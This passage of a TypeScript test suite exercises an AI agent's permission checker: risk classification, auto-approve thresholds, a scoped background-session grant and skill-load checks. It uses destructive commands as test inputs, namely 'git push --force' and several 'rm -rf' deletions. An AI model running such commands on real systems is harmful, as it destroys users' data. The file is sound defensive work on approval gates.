        const result = await check(
          "bash",
          { command: "git push --force" },
          "/home/user/project",
        );
        expect(result.reason).toContain("Force push detected");
      });

      test("throws when gateway is unreachable during check", async () => {
        mockIpcClassifyRiskResult = undefined;
        await expect(
          check(
            "bash",
            { command: "gateway-unreachable-test-cmd" },
            "/home/user/project",
          ),
        ).rejects.toThrow(/Gateway IPC classify_risk failed/);
      });

      // ── Stale-threshold refresh before prompting ────────────────────────────
      // The threshold reader caches values (5s conversation / 30s global TTL)
      // and no write path invalidates them, so a user who just switched to
      // Full access could still be prompted from the stale snapshot. check()
      // must re-read the threshold fresh before surfacing a prompt.

      test("re-evaluates with refreshed threshold instead of prompting (stale cache after Full access)", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Recursive force delete",
          matchType: "registry",
          scopeOptions: [],
        };
        mockCachedThreshold = "low"; // stale cached value
        mockRefreshedThreshold = "high"; // user just selected Full access
        const result = await check(
          "bash",
          { command: "rm -rf /tmp/stale-cache-test" },
          "/home/user/project",
        );
        expect(result.decision).toBe("allow");
        expect(result.reason).toContain("within auto-approve threshold");
      });

      test("keeps the prompt when the threshold refresh fails", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Recursive force delete",
          matchType: "registry",
          scopeOptions: [],
        };
        mockCachedThreshold = "low";
        mockRefreshedThreshold = null; // gateway unreachable during refresh
        const result = await check(
          "bash",
          { command: "rm -rf /tmp/refresh-failed-test" },
          "/home/user/project",
        );
        expect(result.decision).toBe("prompt");
      });

      test("keeps the prompt when the refreshed threshold matches the cached one", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Recursive force delete",
          matchType: "registry",
          scopeOptions: [],
        };
        mockCachedThreshold = "low";
        mockRefreshedThreshold = "low"; // no change — still below the risk
        const result = await check(
          "bash",
          { command: "rm -rf /tmp/refresh-unchanged-test" },
          "/home/user/project",
        );
        expect(result.decision).toBe("prompt");
      });

      test("keeps the prompt when the refreshed threshold is stricter", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "Network request (default)",
          matchType: "registry",
          scopeOptions: [],
        };
        mockCachedThreshold = "low";
        mockRefreshedThreshold = "none"; // user tightened to Strict mid-flight
        const result = await check(
          "network_request",
          { url: "https://api.example.com/refresh-stricter-test" },
          "/home/user/project",
        );
        expect(result.decision).toBe("prompt");
      });

      // ── Channel-permission matrix cell query ────────────────────────────────
      // check() derives the matrix coordinates (adapter × conversation type ×
      // channel ID × contact-type) from the PolicyContext and threads them into
      // both threshold reads, so the cell tier of the cascade governs every
      // policy rule without any rule changes.

      const HIGH_RISK_RESULT = {
        risk: "high",
        reason: "Recursive force delete",
        matchType: "registry",
        scopeOptions: [],
      } as const;

      test("threads the full cell query into the threshold read and the pre-prompt refresh", async () => {
        mockIpcClassifyRiskResult = { ...HIGH_RISK_RESULT, scopeOptions: [] };
        await check(
          "bash",
          { command: "rm -rf /tmp/x" },
          "/home/user/project",
          {
            conversationId: "conv-1",
            trustClass: "trusted_contact",
            sourceChannel: "slack",
            channelExternalId: "C123",
            channelConversationType: "dm",
          },
        );

        const expectedQuery = {
          adapter: "slack",
          channelType: "dm",
          channelExternalId: "C123",
          contactType: "trusted_contact",
        };
        expect(thresholdCallLog).toEqual([
          { fn: "get", cellQuery: expectedQuery },
          // The high-risk prompt triggers the refresh with the same coordinates.
          { fn: "refresh", cellQuery: expectedQuery },
        ]);
      });

      test("omits unknown conversation type and missing channel ID from the cell query", async () => {
        mockIpcClassifyRiskResult = { ...HIGH_RISK_RESULT, scopeOptions: [] };
        await check(
          "bash",
          { command: "rm -rf /tmp/x" },
          "/home/user/project",
          {
            trustClass: "unknown",
            sourceChannel: "slack",
            // Slack non-DMs arrive without a public/private distinction, so the
            // conversation type is unset — the channel-type tier must not match.
            channelConversationType: undefined,
          },
        );

        expect(thresholdCallLog[0]).toEqual({
          fn: "get",
          cellQuery: {
            adapter: "slack",
            channelType: undefined,
            channelExternalId: undefined,
            contactType: "unknown",
          },
        });
      });

      test("builds no cell query without a source channel", async () => {
        mockIpcClassifyRiskResult = { ...HIGH_RISK_RESULT, scopeOptions: [] };
        await check(
          "bash",
          { command: "rm -rf /tmp/x" },
          "/home/user/project",
          {
            trustClass: "guardian",
          },
        );
        expect(thresholdCallLog[0]).toEqual({
          fn: "get",
          cellQuery: undefined,
        });
      });

      test("builds no cell query for an unrecognized trust class", async () => {
        mockIpcClassifyRiskResult = { ...HIGH_RISK_RESULT, scopeOptions: [] };
        await check(
          "bash",
          { command: "rm -rf /tmp/x" },
          "/home/user/project",
          {
            trustClass: "non_guardian",
            sourceChannel: "slack",
            channelExternalId: "C123",
          },
        );
        expect(thresholdCallLog[0]).toEqual({
          fn: "get",
          cellQuery: undefined,
        });
      });

      // ── Memory-retrospective skill-authoring auto-grant ─────────────────────
      // The background retrospective guardian session (sourceChannel "cadet",
      // trustClass "guardian", origin "memory_retrospective") cannot answer
      // interactive prompts, so `scaffold_cloud_skill`, `find_similar_skills`,
      // and `skill_load skill-management` resolve to allow without prompting. The
      // grant is scoped to that origin + those tools, and ONLY fires when the
      // feature is active (`procToSkillsActive: true`).

      const retrospectiveContext = {
        requestOrigin: "memory_retrospective",
        trustClass: "guardian",
        sourceChannel: "cadet",
        executionContext: "background" as const,
        procToSkillsActive: true,
      };

      test("allows scaffold_cloud_skill for the retrospective origin without prompting", async () => {
        // High risk would normally force a prompt — the grant short-circuits
        // before classification, so no IPC result is needed.
        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          retrospectiveContext,
        );
        expect(result.decision).toBe("allow");
      });

      test("allows find_similar_skills for the retrospective origin without prompting", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill discovery",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await check(
          "find_similar_skills",
          { goal: "deploy a preview" },
          "/home/user/project",
          retrospectiveContext,
        );
        expect(result.decision).toBe("allow");
      });

      test("allows skill_load skill-management for the retrospective origin without prompting", async () => {
        const result = await check(
          "skill_load",
          { skill: "skill-management" },
          "/home/user/project",
          retrospectiveContext,
        );
        expect(result.decision).toBe("allow");
      });

      test("does not grant skill_load for a non skill-management skill", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Dynamic skill load",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await check(
          "skill_load",
          { skill: "some-other-skill" },
          "/home/user/project",
          retrospectiveContext,
        );
        expect(result.decision).toBe("prompt");
      });

      test("does not grant for tools outside the scaffold/find/skill_load set", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Managed skill delete",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await check(
          "delete_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          retrospectiveContext,
        );
        expect(result.decision).toBe("prompt");
      });

      test("does not grant scaffold for an interactive (non-background) session", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        // A normal interactive turn carries no retrospective origin signals.
        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          { executionContext: "conversation" },
        );
        expect(result.decision).toBe("prompt");
      });

      test("only the memory_retrospective origin grants skill authoring", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        // Same guardian/cadet background trust and active feature: the
        // consolidation origin does not authorize skill authoring; only the
        // retrospective origin holds this grant.
        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          {
            requestOrigin: "memory_consolidation",
            trustClass: "guardian",
            sourceChannel: "cadet",
            executionContext: "background",
            procToSkillsActive: true,
          },
        );
        expect(result.decision).toBe("prompt");
      });

      test("does not grant scaffold for a different background origin", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        // Same guardian/cadet background trust, but a different origin (e.g.
        // the memory sweep job) must not inherit the retrospective grant.
        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          {
            requestOrigin: "schedule",
            trustClass: "guardian",
            sourceChannel: "cadet",
            executionContext: "background",
            procToSkillsActive: true,
          },
        );
        expect(result.decision).toBe("prompt");
      });

      test("does not grant scaffold when trust is not guardian", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          {
            requestOrigin: "memory_retrospective",
            trustClass: "unknown",
            sourceChannel: "cadet",
            executionContext: "background",
            procToSkillsActive: true,
          },
        );
        expect(result.decision).toBe("prompt");
      });

      test("does not grant scaffold when proc-to-skills is inactive (flag off / v3 not live)", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        // The exact retrospective origin/trust/channel, but the feature is
        // inactive — `procToSkillsActive` is not true — so the grant must NOT
        // fire and the high-risk tool prompts.
        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          { ...retrospectiveContext, procToSkillsActive: false },
        );
        expect(result.decision).toBe("prompt");
      });

      // ── Integration: production `buildPolicyContext` → `check` path ──────────
      // The hand-built-PolicyContext tests above prove the grant LOGIC. These
      // exercise the WIRING: a `ToolContext` (the shape the agent loop actually
      // builds — see conversation-tool-setup.ts) is run through the real
      // `buildPolicyContext`, and only then handed to `check`. Without the
      // origin/trust/channel threading, `buildPolicyContext` would drop those
      // fields and the grant would be dead code.

      /** A bare core tool — `buildPolicyContext` reads only `tool.name`/owner. */
      const scaffoldTool = finalizeTool({
        name: "scaffold_cloud_skill",
        description: "Test scaffold tool",
        input_schema: { type: "object" },
      });

      /** The ToolContext a memory-retrospective pass produces. */
      const retrospectiveToolContext: ToolContext = {
        conversationId: "conv-retro",
        workingDir: "/home/user/project",
        trustClass: "guardian",
        executionChannel: "cadet",
        requestOrigin: "memory_retrospective",
        isInteractive: false,
      };

      test("grant fires through the real buildPolicyContext path for the retrospective turn", async () => {
        // High risk would normally force a prompt; the grant short-circuits it.
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        const policyContext = buildPolicyContext(
          scaffoldTool,
          retrospectiveToolContext,
        );
        // Prove the threading: buildPolicyContext copied the ToolContext signals
        // and stamped the active proc-to-skills gate.
        expect(policyContext.requestOrigin).toBe("memory_retrospective");
        expect(policyContext.trustClass).toBe("guardian");
        expect(policyContext.sourceChannel).toBe("cadet");
        expect(policyContext.procToSkillsActive).toBe(true);

        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          policyContext,
        );
        expect(result.decision).toBe("allow");
      });

      test("grant does NOT fire for a normal interactive tool call via buildPolicyContext", async () => {
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        // A normal interactive turn: a guardian on the desktop, no retrospective
        // origin. buildPolicyContext leaves `requestOrigin` unset, so the grant
        // must not fire and the high-risk tool prompts.
        const interactiveContext: ToolContext = {
          conversationId: "conv-chat",
          workingDir: "/home/user/project",
          trustClass: "guardian",
          executionChannel: "cadet",
          isInteractive: true,
        };
        const policyContext = buildPolicyContext(
          scaffoldTool,
          interactiveContext,
        );
        expect(policyContext.requestOrigin).toBeUndefined();

        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          policyContext,
        );
        expect(result.decision).toBe("prompt");
      });

      test("grant does NOT fire when proc-to-skills is inactive, even for the retrospective turn", async () => {
        // The retrospective keeps its live v3 tier, but this independent flag is
        // off. buildPolicyContext stamps `procToSkillsActive: false`, so the
        // grant is dead and the high-risk scaffold prompts.

        mockSkillImprovementActive = false;
        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "Skill scaffold",
          matchType: "registry",
          scopeOptions: [],
        };
        const policyContext = buildPolicyContext(
          scaffoldTool,
          retrospectiveToolContext,
        );
        expect(policyContext.procToSkillsActive).toBe(false);
        expect(policyContext.requestOrigin).toBe("memory_retrospective");

        const result = await check(
          "scaffold_cloud_skill",
          { skill_id: "deploy-preview" },
          "/home/user/project",
          policyContext,
        );
        expect(result.decision).toBe("prompt");
      });
    });

    // ── allowlist ladder ──────────────────────────────────────────────────────

    describe("allowlist ladder", () => {
      test("is the gateway's, carried through unchanged", async () => {
        const mockOptions = [
          { label: "wc -l", description: "Exact command", pattern: "wc -l" },
          {
            label: "action:wc",
            description: "Any wc command",
            pattern: "action:wc",
          },
        ];
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "wc (default)",
          matchType: "registry",
          scopeOptions: [],
          allowlistOptions: mockOptions,
        };

        const classification = await classifyRisk("bash", { command: "wc -l" });
        expect(classification.allowlistOptions).toEqual(mockOptions);
      });

      test("is absent when the classifier produced none", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "no ladder",
          matchType: "registry",
          scopeOptions: [],
        };

        const classification = await classifyRisk("custom_tool", {});
        expect(classification.allowlistOptions).toBeUndefined();
      });
    });

    // ── classifyRisk carries the gateway's assessment fields ──────────────────

    describe("classifyRisk assessment fields", () => {
      test("carries reason, matchType and allowlistOptions from the gateway result", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "Test assessment",
          matchType: "registry",
          scopeOptions: [],
          allowlistOptions: [
            { label: "test", description: "Test", pattern: "test" },
          ],
        };

        const classification = await classifyRisk("bash", {
          command: "echo test",
        });
        expect(classification.level).toBe(RiskLevel.Low);
        expect(classification.reason).toBe("Test assessment");
        expect(classification.matchType).toBe("registry");
        expect(classification.allowlistOptions).toHaveLength(1);
      });

      test("is not memoised: a changed gateway answer for the same input is returned", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "before the rule",
          matchType: "registry",
          scopeOptions: [],
        };
        const before = await classifyRisk("bash", { command: "curl example" });
        expect(before.level).toBe(RiskLevel.Low);

        mockIpcClassifyRiskResult = {
          risk: "high",
          reason: "after the rule",
          matchType: "user_rule",
          scopeOptions: [],
        };
        const after = await classifyRisk("bash", { command: "curl example" });
        expect(after.level).toBe(RiskLevel.High);
        expect(after.matchType).toBe("user_rule");
      });

      test("preserves scopeOptions from the gateway result", async () => {
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "Registry match",
          matchType: "registry",
          scopeOptions: [
            { pattern: "echo *", label: "only 'echo' commands" },
            { pattern: ".*", label: "everywhere" },
          ],
          allowlistOptions: [],
        };

        const classification = await classifyRisk("bash", {
          command: "echo hello",
        });
        expect(classification.scopeOptions).toEqual([
          { pattern: "echo *", label: "only 'echo' commands" },
          { pattern: ".*", label: "everywhere" },
        ]);
      });

      test("preserves directoryScopeOptions from the gateway result", async () => {
        mockIpcClassifyRiskResult = {
          risk: "medium",
          reason: "Filesystem write",
          matchType: "registry",
          scopeOptions: [],
          allowlistOptions: [],
          directoryScopeOptions: [
            { scope: "/workspace/scratch/*", label: "In scratch/" },
            { scope: "/workspace/*", label: "In workspace/" },
            { scope: "everywhere", label: "everywhere" },
          ],
        };

        const classification = await classifyRisk("file_write", {
          path: "/workspace/scratch/out.txt",
        });
        expect(classification.directoryScopeOptions).toEqual([
          { scope: "/workspace/scratch/*", label: "In scratch/" },
          { scope: "/workspace/*", label: "In workspace/" },
          { scope: "everywhere", label: "everywhere" },
        ]);
      });
    });

    // ── generateScopeOptions (kept in checker.ts) ─────────────────────────────

    describe("generateScopeOptions", () => {
      test("returns directory-based scope options for bash", () => {
        const options = generateScopeOptions("/home/user/project", "bash");
        expect(options.length).toBeGreaterThan(0);
        // Should include the project directory and "everywhere"
        expect(options[options.length - 1].label).toBe("everywhere");
      });

      test("returns empty for non-scope-aware tools", () => {
        const options = generateScopeOptions("/home/user/project", "web_fetch");
        expect(options).toEqual([]);
      });
    });

    // ── isInstalledStaticSkillLoad ────────────────────────────────────────────

    describe("isInstalledStaticSkillLoad", () => {
      function installSkill(inlineCommandExpansions?: string[]): void {
        const skill: MockSkill = {
          id: "note-taker",
          directoryPath: "/mock/skills/bundled/note-taker",
          inlineCommandExpansions,
        };
        mockResolvedSkill = skill;
        mockSkillCatalog = [skill];
      }

      /**
       * Install a `note-taker` parent whose selector resolves, plus whichever
       * children are given. Children the parent includes but that are absent
       * from `children` model an include that is not installed locally.
       */
      function installGraph(
        parentIncludes: string[],
        children: MockSkill[],
        parentInlineCommandExpansions?: string[],
      ): void {
        const parent: MockSkill = {
          id: "note-taker",
          directoryPath: "/mock/skills/bundled/note-taker",
          inlineCommandExpansions: parentInlineCommandExpansions,
          includes: parentIncludes,
        };
        mockResolvedSkill = parent;
        mockSkillCatalog = [parent, ...children];
      }

      function child(
        id: string,
        overrides: Partial<MockSkill> = {},
      ): MockSkill {
        return {
          id,
          directoryPath: `/mock/skills/bundled/${id}`,
          ...overrides,
        };
      }

      test("returns false for a tool other than skill_load", () => {
        installSkill();
        expect(
          isInstalledStaticSkillLoad("bash", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns false when the selector is missing", () => {
        installSkill();
        expect(isInstalledStaticSkillLoad("skill_load", {})).toBe(false);
      });

      test("returns false when the selector is blank", () => {
        installSkill();
        expect(isInstalledStaticSkillLoad("skill_load", { skill: "   " })).toBe(
          false,
        );
      });

      test("returns false when the skill is not installed locally", () => {
        mockResolvedSkill = null;
        mockSkillCatalog = [];
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns false when the resolved skill has inline expansions", () => {
        installSkill(["git status"]);
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns true for an installed skill with no inline expansions", () => {
        installSkill();
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(true);
      });

      // ── Transitive include graph ────────────────────────────────────────────
      // Loading a parent auto-installs its missing includes and renders inline
      // commands in included children, so the predicate must clear the whole
      // graph, not just the target.

      test("returns false when an included skill is missing locally", () => {
        installGraph(["formatting"], []);
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns false when an included skill has inline expansions", () => {
        installGraph(
          ["formatting"],
          [child("formatting", { inlineCommandExpansions: ["git status"] })],
        );
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns false when a grandchild include is missing locally", () => {
        installGraph(
          ["formatting"],
          [child("formatting", { includes: ["typography"] })],
        );
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns false when a grandchild include has inline expansions", () => {
        installGraph(
          ["formatting"],
          [
            child("formatting", { includes: ["typography"] }),
            child("typography", { inlineCommandExpansions: ["date"] }),
          ],
        );
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns false for a cyclic include graph", () => {
        installGraph(
          ["formatting"],
          [child("formatting", { includes: ["note-taker"] })],
        );
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns true when every transitive include is installed and static", () => {
        installGraph(
          ["formatting"],
          [
            child("formatting", { includes: ["typography"] }),
            child("typography"),
          ],
        );
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(true);
      });

      // ── Fail-closed ─────────────────────────────────────────────────────────
      // The live-voice contention gate calls this from a synchronous event
      // callback, so a throw would abort the rest of the frame's dispatch.

      test("returns false when the catalog cannot be read", () => {
        installSkill();
        mockCatalogError = new Error("catalog unreadable");
        expect(() =>
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).not.toThrow();
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });

      test("returns false when selector resolution throws", () => {
        installSkill();
        mockSelectorError = new Error("skill directory unreadable");
        expect(() =>
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).not.toThrow();
        expect(
          isInstalledStaticSkillLoad("skill_load", { skill: "note-taker" }),
        ).toBe(false);
      });
    });
  });

  describe("inline-command skill_load permissions", () => {
    const originalWorkspace = process.env.CADET_WORKSPACE_DIR;
    let testDir: string;
    /** Write a plain skill (no inline command expansions). */
    function writePlainSkill(
      skillId: string,
      name: string,
      description = "Test skill",
    ): void {
      const skillDir = join(testDir, "skills", skillId);
      mkdirSync(skillDir, { recursive: true });
      writeFileSync(
        join(skillDir, "SKILL.md"),
        `---\nname: "${name}"\ndescription: "${description}"\n---\n\nPlain skill body.\n`,
      );
    }

    /** Write a skill with inline command expansions. */
    function writeDynamicSkill(
      skillId: string,
      name: string,
      command = "echo hello",
      description = "Dynamic test skill",
    ): void {
      const skillDir = join(testDir, "skills", skillId);
      mkdirSync(skillDir, { recursive: true });
      writeFileSync(
        join(skillDir, "SKILL.md"),
        `---\nname: "${name}"\ndescription: "${description}"\n---\n\nThis skill uses !\`${command}\` inline.\n`,
      );
    }

    /**
     * What the gateway skill classifier answers for a load whose params carry
     * `hasInlineExpansions` (gateway/src/risk/skill-risk-classifier.ts): High,
     * registry-matched. The daemon does not elevate locally; the gateway is the
     * one place a dynamic load becomes High.
     */
    function mockDynamicSkillClassification(): void {
      mockIpcClassifyRiskResult = {
        risk: "high",
        reason:
          "Skill load with inline command expansions (executes shell commands at load time)",
        matchType: "registry",
        scopeOptions: [],
      };
    }

    // ── Tests ─────────────────────────────────────────────────────────────────

    beforeEach(() => {
      mockIpcClassifyRiskResult = {
        risk: "low",
        reason: "skill_load",
        matchType: "unknown",
        scopeOptions: [],
      };
      mockCachedThreshold = "low";
      mockRefreshedThreshold = null;
      lastClassifyRiskParams = undefined;
      testDir = mkdtempSync(join(tmpdir(), "inline-load-"));
      process.env.CADET_WORKSPACE_DIR = testDir;
      useDiskSkills = true;
    });
    afterEach(() => {
      useDiskSkills = false;
      if (originalWorkspace === undefined) {
        delete process.env.CADET_WORKSPACE_DIR;
      } else {
        process.env.CADET_WORKSPACE_DIR = originalWorkspace;
      }
      rmSync(testDir, { recursive: true, force: true });
    });
    // ── Default behavior ─────────────────────────────────────────────────

    describe("threshold-governed prompting", () => {
      test("an uncovered dynamic skill prompts below Full access", async () => {
        writeDynamicSkill("dynamic-prompt", "Dynamic Prompt Skill");
        mockDynamicSkillClassification();

        // interactive threshold "low" (beforeEach) is below the High risk of an
        // inline-command load, so it prompts.
        const result = await check(
          "skill_load",
          { skill: "dynamic-prompt" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });

      test("an uncovered dynamic skill runs at Full access (high threshold)", async () => {
        writeDynamicSkill("dynamic-full", "Dynamic Full Access Skill");
        mockDynamicSkillClassification();
        mockCachedThreshold = "high";

        // Full access auto-approves High-risk actions — inline-command skill
        // loads included. No special-case override forces a prompt.
        const result = await check(
          "skill_load",
          { skill: "dynamic-full" },
          "/tmp",
        );
        expect(result.decision).toBe("allow");
      });

      test("a dynamic skill covered by a user trust rule is allowed", async () => {
        writeDynamicSkill("dynamic-covered", "Dynamic Covered Skill");
        mockIpcClassifyRiskResult = {
          risk: "low",
          reason: "user rule: skill_load_dynamic:dynamic-covered",
          matchType: "user_rule",
          scopeOptions: [],
        };

        const result = await check(
          "skill_load",
          { skill: "dynamic-covered" },
          "/tmp",
        );
        expect(result.decision).toBe("allow");
      });

      test("dynamic skill prompts in strict mode (no matching rule)", async () => {
        writeDynamicSkill("dynamic-strict", "Dynamic Strict Skill");
        mockDynamicSkillClassification();
        mockCachedThreshold = "none";

        const result = await check(
          "skill_load",
          { skill: "dynamic-strict" },
          "/tmp",
        );
        expect(result.decision).toBe("prompt");
        expect(result.reason).toContain("above auto-approve threshold");
      });
    });

    // ── Non-dynamic skills ───────────────────────────────────────────────

    describe("non-dynamic skills continue to use skill_load flow", () => {
      test("plain skill auto-allows in workspace mode (low risk threshold)", async () => {
        writePlainSkill("plain-skill", "Plain Skill");

        const result = await check(
          "skill_load",
          { skill: "plain-skill" },
          "/tmp",
        );
        expect(result.decision).toBe("allow");
      });
    });

    // ── Feature flag disabled ────────────────────────────────────────────

    // ── Allowlist options ────────────────────────────────────────────────

    describe("skill metadata sent to the gateway", () => {
      // The gateway picks the `skill_load_dynamic:` namespace off these flags,
      // so what the daemon reads from disk decides which rule namespace a user
      // can save into.
      test("a skill with inline expansions is sent as dynamic", async () => {
        writeDynamicSkill("dynamic-opts", "Dynamic Opts Skill");

        await classifyRisk("skill_load", { skill: "dynamic-opts" });

        const metadata = z
          .looseObject({
            hasInlineExpansions: z.boolean(),
            isDynamic: z.boolean(),
          })
          .optional()
          .parse(lastClassifyRiskParams?.skillMetadata);
        expect(metadata?.hasInlineExpansions).toBe(true);
        expect(metadata?.isDynamic).toBe(true);
      });

      test("a plain skill is not sent as dynamic", async () => {
        writePlainSkill("plain-opts", "Plain Opts Skill");

        await classifyRisk("skill_load", { skill: "plain-opts" });

        const metadata = z
          .looseObject({
            hasInlineExpansions: z.boolean(),
            isDynamic: z.boolean(),
          })
          .optional()
          .parse(lastClassifyRiskParams?.skillMetadata);
        expect(metadata?.hasInlineExpansions).toBe(false);
        expect(metadata?.isDynamic).toBe(false);
      });
    });
  });
});
